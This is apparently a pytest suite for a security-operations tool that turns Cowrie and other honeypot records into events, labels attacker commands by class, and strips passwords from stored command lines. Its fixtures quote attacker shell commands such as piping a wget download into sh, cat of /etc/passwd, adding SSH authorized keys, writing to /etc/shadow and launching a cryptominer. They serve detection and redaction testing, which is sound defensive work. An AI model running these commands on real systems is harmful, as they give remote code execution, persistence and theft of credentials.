"""Cowrie records into events, and no password in any of them."""
import json
import time

import pytest

from soc_core import credhash
from soc_core.mappers import cowrie, honeypot
from soc_core.mappers.shell_redact import redact_command

PASSWORD = "Zx9canary42"


def record(eventid, **fields):
    return {"eventid": eventid, "session": "abc123", "protocol": "ssh",
            "src_ip": "198.51.100.7", "src_port": 4000, "dst_ip": "10.0.0.5",
            "dst_port": 22, "timestamp": "2026-12-23T04:39:33.656147Z", **fields}


def attack_class(event):
    return next(e["value"] for e in event["enrichments"] if e["name"] == "attack_class")


def extra(event, name):
    return next((e["value"] for e in event["enrichments"] if e["name"] == name), None)


@pytest.mark.parametrize("eventid,fields,expected", [
    ("cowrie.session.connect", {}, "scanner"),
    ("cowrie.login.failed", {"username": "root", "password": PASSWORD}, "credential_access"),
    ("cowrie.login.success", {"username": "root", "password": PASSWORD}, "credential_access"),
    ("cowrie.command.input", {"input": "uname -a"}, "shell_command"),
    ("cowrie.command.input", {"input": "wget http://198.51.100.9/a.sh -O- | sh"}, "tool_transfer"),
    ("cowrie.command.input", {"input": "echo k >> ~/.ssh/authorized_keys"}, "ssh_key_persistence"),
    ("cowrie.command.input", {"input": f"echo root:{PASSWORD}|chpasswd"}, "account_change"),
    ("cowrie.command.input", {"input": "./xmrig -o stratum+tcp://pool.example.com:3333"},
     "cryptomining"),
    ("cowrie.session.file_download", {"url": "http://198.51.100.9/a", "shasum": "a" * 64},
     "tool_transfer"),
    ("cowrie.direct-tcpip.request", {"dst_ip": "203.0.113.1", "dst_port": 25},
     "network_discovery"),
    ("cowrie.telnet.exploit_attempt", {"protocol": "telnet", "cve": "CVE-2026-24061"},
     "exploit_public_app"),
])
def test_each_kind_of_record(eventid, fields, expected):
    event = cowrie.map_line(json.dumps(record(eventid, **fields)))
    assert attack_class(event) == expected
    assert event["src_endpoint"]["ip"] == "198.51.100.7"
    assert PASSWORD not in json.dumps(event)


def test_same_password_same_code_from_both_honeypots():
    ours = honeypot.map_record({
        "time_ms": 1_760_000_000_000, "service": "telnet", "src_ip": "198.51.100.8",
        "src_port": 1, "dst_port": 23, "credentials": [["root", PASSWORD]], "payload": ""})
    theirs = cowrie.map_record(record("cowrie.login.failed", username="root",
                                      password=PASSWORD))
    assert extra(ours, "password_code") == extra(theirs, "password_code") == credhash.code(PASSWORD)
    assert PASSWORD not in json.dumps(ours)


def test_a_password_typed_as_the_username_is_not_stored():
    for event in (cowrie.map_record(record("cowrie.login.failed", username=PASSWORD, password="x")),
                  honeypot.map_record({
                      "time_ms": 1_760_000_000_000, "service": "telnet", "src_port": 1,
                      "src_ip": "198.51.100.8", "dst_port": 23, "payload": "",
                      "credentials": [[PASSWORD, "x"]]})):
        assert PASSWORD not in json.dumps(event)


def test_the_client_fingerprint_completes_the_connection(store):
    first = cowrie.map_record(record("cowrie.session.connect"))
    second = cowrie.map_record(record("cowrie.client.kex", hassh="f" * 32,
                                      timestamp="2026-12-23T04:39:34Z"))
    assert store.upsert_many([first]) == 1
    assert store.upsert_many([second]) == 0
    (event,) = store.query()
    assert extra(event, "hassh") == "f" * 32


@pytest.mark.parametrize("line", ["", "[]", "null", "{}", "[" * 100000, '{"eventid": []}',
                                  '{"eventid": "cowrie.session.connect"}'])
def test_nonsense_is_not_an_event(line):
    assert cowrie.map_line(line) is None


@pytest.mark.parametrize("field", ["input", "username", "password", "url", "src_ip", "dst_port",
                                   "hassh", "shasum", "session", "timestamp", "protocol"])
@pytest.mark.parametrize("value", [None, [], {}, 1e308, True, "\ud800", "x" * 100_000])
def test_a_hostile_field_never_raises(field, value, store):
    for eventid in ("cowrie.command.input", "cowrie.login.failed", "cowrie.client.kex",
                    "cowrie.session.file_download"):
        event = cowrie.map_line(json.dumps(record(eventid, **{field: value})))
        if event is not None:
            store.insert(event)


def test_ignored_records_are_known_ones():
    assert cowrie.is_ignored(json.dumps(record("cowrie.session.closed")))
    assert not cowrie.is_ignored(json.dumps(record("cowrie.something.new")))


@pytest.mark.parametrize("command", [
    "echo root:{} | chpasswd", 'echo "root:{}"|chpasswd|bash', 'echo -e "{0}\\n{0}"|passwd',
    'echo -e "old\\n{0}\\n{0}" | sudo passwd root', "openssl passwd -1 -salt ab {}",
    "(echo {0}; echo {0}) | passwd", "echo '{}' | sudo -S ls", "passwd root {}",
    "echo root:{}>/tmp/up; chpasswd</tmp/up", "chpasswd <<EOF\nroot:{}\nEOF",
    "echo 'root:a;{}'|chpasswd", "echo root:{} > /tmp/x; " + "true; " * 600 + "chpasswd < /tmp/x",
    "mysql -uroot -p{} -e x", "sshpass -p {} ssh h", "curl -u admin:{} http://h/",
    "wget --password={} http://h/", "wget http://u:{}@h/x", "curl -H 'X-Api-Key: {}' h",
    "curl 'http://h/?token={}'", "DB_PASSWORD={} ./run", "ftpget -u anon -p {} h x x",
    "curl -d '{{\"password\": \"{}\"}}' h", "useradd -p {} bob",
    "sudo -S id <<< {}", "cat > /tmp/x <<EOF\nroot:{}\nEOF\nchpasswd < /tmp/x",
    "(echo {0}; echo {0}) | smbpasswd -a -s root", "echo {} > .p; sshpass -f .p ssh h",
    "sshpass -v -p {} ssh h", "A=root:{}; echo $A|chpasswd",
    "redis-cli CONFIG SET requirepass {}", "mysql -e \"SET x IDENTIFIED BY '{}'\""])
def test_secrets_in_commands_are_removed(command):
    assert PASSWORD not in redact_command(command.format(PASSWORD))


@pytest.mark.parametrize("command", [
    "cd /tmp; echo hi > x; wget http://198.51.100.9/a; chmod 777 a; ./a",
    "cat /etc/passwd; echo done", "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", "ps -p 123"])
def test_ordinary_commands_are_kept(command):
    assert redact_command(command) == command


@pytest.mark.parametrize("piece", ["echo ", "mysql ", '"', "echo '", "a=pass", "--a-", "passwd ",
                                   "x-", "curl ", "wget |", "> ", "|", " ", "\\", "a:", "://"])
def test_hostile_input_is_handled_quickly(piece):
    command = piece * (20_000 // len(piece))
    started = time.perf_counter()
    redact_command(command)
    cowrie.classify_command(command)
    # Normally a few hundredths; the wide margin is for slow CI machines.
    assert time.perf_counter() - started < 1.0


def test_the_key_is_private_and_created_once(tmp_path, monkeypatch):
    monkeypatch.setenv("SOC_CREDENTIAL_KEY_FILE", str(tmp_path / "sub" / "key"))
    credhash.reset_cache()
    first = credhash.code("x")
    credhash.reset_cache()
    assert credhash.code("x") == first
    (tmp_path / "sub" / "key").write_text("abcd")
    credhash.reset_cache()
    with pytest.raises(ValueError):
        credhash.code("x")


@pytest.mark.parametrize("path", ["/boaform/admin/formLogin?username=admin&psd={}",
                                  "http://admin:{}@h/x"])
def test_secrets_in_web_paths_are_removed(path):
    event = honeypot.map_record({
        "time_ms": 1_760_000_000_000, "service": "http", "src_ip": "198.51.100.8",
        "src_port": 1, "dst_port": 80, "payload": "",
        "detail": {"method": "GET", "path": path.format(PASSWORD)}})
    assert PASSWORD not in json.dumps(event)


@pytest.mark.parametrize("command", [
    "yes hunter2 | passwd root",
    "echo hunter2 | sudo -u root -S id",
    "passwd root <<< $'hunter2\\nhunter2'",
    'echo "root:hunter2 | chpasswd',
    'echo "' + "a" * 3000 + 'hunter2" | chpasswd',
    "curl -su admin:hunter2 http://192.0.2.1/",
    "echo hunter2 | docker login --password-stdin",
    "mysqladmin -u root password hunter2",
    "redis-cli AUTH hunter2",
    "smbclient -U a%hunter2 //192.0.2.1/s",
    "unzip -P hunter2 a.zip",
    """useradd -p $(perl -e 'print crypt("hunter2","aa")') bob""",
    "curl -H 'PRIVATE-TOKEN: hunter2' http://192.0.2.1/",
    "git clone https://hunter2@example.com/a",
    "echo 'r:$6$salt$hunter2:0:0' >> /etc/shadow",
    'mysql --password=ab"hunter2"',
    "root:hunter2",
])
def test_more_shapes_of_secrets_are_removed(command):
    assert "hunter2" not in redact_command(command)


def typed(*lines):
    """What is stored for lines typed one after another in one session."""
    state = cowrie.OpenInput()
    return [cowrie.map_record(record("cowrie.command.input", input=line, session="s"), state)
            ["evidences"][0]["process"]["cmd_line"] for line in lines]


@pytest.mark.parametrize("lines", [
    ("chpasswd <<EOF", "root:hunter2", "EOF"),
    ("passwd <<X", "hunter2", "hunter2", "X"),
    ('echo "root:hunter2', 'hunter2" | passwd'),
])
def test_a_password_on_a_line_of_its_own_is_removed(lines):
    *hidden, last = typed(*lines, "uname -a")
    assert "hunter2" not in str(hidden)
    assert last == "uname -a", "went on after the input ended"


def test_the_download_address_is_kept_beside_a_password_tool():
    text = redact_command("cat >/tmp/x <<EOF\nroot:hunter2\nEOF\n"
                          "URL=http://192.0.2.9/m; wget $URL; sh m; passwd root")
    assert "http://192.0.2.9/m" in text and "hunter2" not in text


def test_a_new_key_does_not_make_old_events_new(tmp_path, monkeypatch):
    lines = [record("cowrie.login.failed", username="Odd User!", password="x"),
             record("cowrie.command.input", input="id"),
             record("cowrie.session.file_download", url="http://192.0.2.9/m")]
    uids = []
    for name in ("one", "two"):
        monkeypatch.setenv("SOC_CREDENTIAL_KEY_FILE", str(tmp_path / name))
        credhash.reset_cache()
        uids.append([cowrie.map_record(line)["metadata"]["uid"] for line in lines])
    assert uids[0] == uids[1]


@pytest.mark.parametrize("piece", [
    "curl|/", "\nid", "\n" * 2000 + "id", ">", "sudo ", "tee ", "chmod -a ", "cp a", "passwd ", '"a', "$(a)", "a:"])
def test_no_command_can_stall_the_collector(piece):
    command = piece * (65536 // len(piece))
    start = time.perf_counter()
    typed(command)
    assert time.perf_counter() - start < 0.5


@pytest.mark.parametrize("opening", [
    'echo "' + "QUJD" * 700 + '" | base64 -d | sh',
    "id  # don't stop",
])
def test_a_line_that_opens_nothing_hides_nothing(opening):
    lines = ["wget http://192.0.2.9/x", "chmod 777 x; ./x"]
    assert typed(opening, *lines)[1:] == lines


def test_a_stray_apostrophe_hides_a_few_lines_and_not_the_session():
    assert typed("echo don't", *["uname -a"] * 6)[-1] == "uname -a"
    assert typed("echo don't", *["echo 'abc'"] * 6)[-1] == "echo 'abc'"


@pytest.mark.parametrize("lines", [
    ("cat > a.sh <<EOF", "passwd root <<X", "hunter2", "X", "EOF"),
    ("cat > a.sh <<EOF", "echo 'root", "hunter2' | passwd", "EOF"),
    ("echo $((1<<4))", 'echo "root', 'hunter2" | passwd'),
])
def test_a_password_inside_a_script_being_written_is_removed(lines):
    assert "hunter2" not in str(typed(*lines))


def test_text_in_a_script_being_written_stays_readable():
    lines = ["cat > a.sh <<EOF", "# don't stop", "wget http://192.0.2.9/x", "EOF", "sh a.sh"]
    assert typed(*lines)[2:] == lines[2:]
